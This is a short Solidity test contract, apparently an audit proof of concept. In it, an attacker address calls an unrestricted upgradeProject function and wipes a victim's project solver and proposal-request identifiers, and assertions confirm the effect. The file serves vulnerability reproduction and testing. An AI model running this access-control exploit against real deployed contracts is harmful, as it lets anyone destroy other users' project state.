// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_90_L08_r1 is ExhibitHarness {
    address constant VICTIM = address(0xBEEF);
    address constant ATTACKER = address(0xCAFE);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));

        // Normal admin setup: enable mockToken and set create-agent cost.
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // Victim creates a project with a proposal request.
        bytes32 pid = bytes32(uint256(0x1234));
        vm.prank(VICTIM);
        blueprint.createProjectIDAndProposalRequest(pid, "base64RecParam", "serverURL");

        (, bytes32 reqBefore,) = blueprint.getProjectInfo(pid);
        assertTrue(reqBefore != bytes32(0), "project should have proposal request");

        // Attacker resets the victim's project via unrestricted upgradeProject.
        bytes memory data = abi.encodeWithSignature("upgradeProject(bytes32)", pid);
        bool ok = _bypass("anyoneCanUpgradeProject", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        // Forbidden effect: critical project identifiers are cleared.
        (address solverAfter, bytes32 reqAfter,) = blueprint.getProjectInfo(pid);
        assertEq(solverAfter, address(0), "solver not cleared");
        assertEq(reqAfter, bytes32(0), "proposal request not cleared");
    }
}
